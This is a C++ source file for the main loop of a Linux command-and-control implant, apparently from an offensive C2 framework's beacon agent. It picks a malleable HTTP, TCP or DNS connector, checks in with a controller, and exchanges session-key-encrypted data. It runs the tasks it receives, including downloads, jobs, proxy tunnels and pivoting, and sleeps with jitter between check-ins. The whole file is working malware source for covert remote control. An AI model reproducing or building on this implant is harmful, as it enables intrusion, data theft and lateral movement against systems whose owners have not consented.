#include "main.h"
#include "linux_compat.h"
#include "utils.h"
#include "Commander.h"
#include "WaitMask.h"
#include "Connector.h"

#if defined(BEACON_OPENMALLEABLEHTTP)
#include "ConnectorOpenMalleableHTTP.h"
#elif defined(BEACON_OPENMALLEABLETCP)
#include "ConnectorOpenMalleableTCP.h"
#elif defined(BEACON_OPENMALLEABLEDNS)
#include "ConnectorOpenMalleableDNS.h"
#endif

#include <stdlib.h>
#include <pthread.h>
#include <sys/eventfd.h>
#include <unistd.h>

Agent* g_Agent;
Connector* g_Connector;

static int g_WakeupEvent = -1;

static Connector* CreateConnector()
{
#if defined(BEACON_OPENMALLEABLEHTTP)
	return new ConnectorOpenMalleableHTTP();
#elif defined(BEACON_OPENMALLEABLETCP)
	return new ConnectorOpenMalleableTCP();
#elif defined(BEACON_OPENMALLEABLEDNS)
	return new ConnectorOpenMalleableDNS();
#endif
}

static int CreateWakeupEvent()
{
	int fd = eventfd(0, EFD_NONBLOCK);
	return fd;
}

static void SignalWakeupEvent(int fd)
{
	if (fd >= 0) {
		uint64_t val = 1;
		write(fd, &val, sizeof(val));
	}
}

static void CloseWakeupEvent(int fd)
{
	if (fd >= 0)
		close(fd);
}

int GetWakeupEvent()
{
	return g_WakeupEvent;
}

void SignalWakeup()
{
	SignalWakeupEvent(g_WakeupEvent);
}

void* AgentMain(void* lpParam)
{
	g_Agent = new Agent();
	g_Connector = CreateConnector();

	g_WakeupEvent = CreateWakeupEvent();

	ULONG beatSize = 0;
	BYTE* beat = g_Agent->BuildBeat(&beatSize);

	if (!g_Connector->SetProfile(&g_Agent->config->profile, beat, beatSize))
		return NULL;

	MemFreeLocal((LPVOID*)&beat, beatSize);

	Packer* packerOut = new Packer();
	packerOut->Pack32(0);

	do {
		if (!g_Connector->WaitForConnection())
			continue;

		do {
			if (packerOut->datasize() > 4) {
				packerOut->Set32(0, packerOut->datasize());
				g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
				packerOut->Clear(TRUE);
				packerOut->Pack32(0);
			}
			else {
				g_Connector->Exchange(nullptr, 0, g_Agent->SessionKey);
			}

			BOOL hasResponse = (g_Connector->RecvSize() > 0 && g_Connector->RecvData());
			if (g_Agent->HasPendingSessionKey && hasResponse) {
				g_Agent->ApplyPendingSessionKey();
				g_Connector->UpdateSessionKey(g_Agent->SessionKey);
			}

			if (hasResponse)
				g_Agent->commander->ProcessCommandTasks(g_Connector->RecvData(), g_Connector->RecvSize(), packerOut);
			g_Connector->RecvClear();

			g_Agent->downloader->ProcessDownloader(packerOut);
			g_Agent->jober->ProcessJobs(packerOut);
			g_Agent->proxyfire->ProcessTunnels(packerOut);
			g_Agent->pivotter->ProcessPivots(packerOut);

			if (g_Agent->IsActive()) {
				const BOOL hasOutput = (packerOut->datasize() >= 8);
				g_Connector->Sleep(g_WakeupEvent, g_Agent->GetWorkingSleep(), g_Agent->config->sleep_delay, g_Agent->config->jitter_delay, hasOutput);
			}

		} while (g_Connector->IsConnected() && g_Agent->IsActive());

		if (!g_Agent->IsActive() && g_Connector->IsConnected()) {
			g_Agent->commander->Exit(packerOut);
			packerOut->Set32(0, packerOut->datasize());
			g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
			g_Connector->RecvClear();

			for (int flushAttempt = 0; g_Connector->HasPendingOutput() && flushAttempt < 60; flushAttempt++) {
				mySleep(500);
				g_Connector->Exchange(nullptr, 0, g_Agent->SessionKey);
				g_Connector->RecvClear();
			}
		}

		g_Connector->Disconnect();

	} while (g_Agent->IsActive());

	packerOut->Clear(FALSE);
	delete packerOut;

	CloseWakeupEvent(g_WakeupEvent);
	g_WakeupEvent = -1;

	g_Connector->CloseConnector();
	AgentExit(g_Agent->config->exit_method);
	return NULL;
}

void AgentExit(const int method)
{
	if (method == 1)
		pthread_exit(NULL);
	else if (method == 2)
		_exit(0);
}
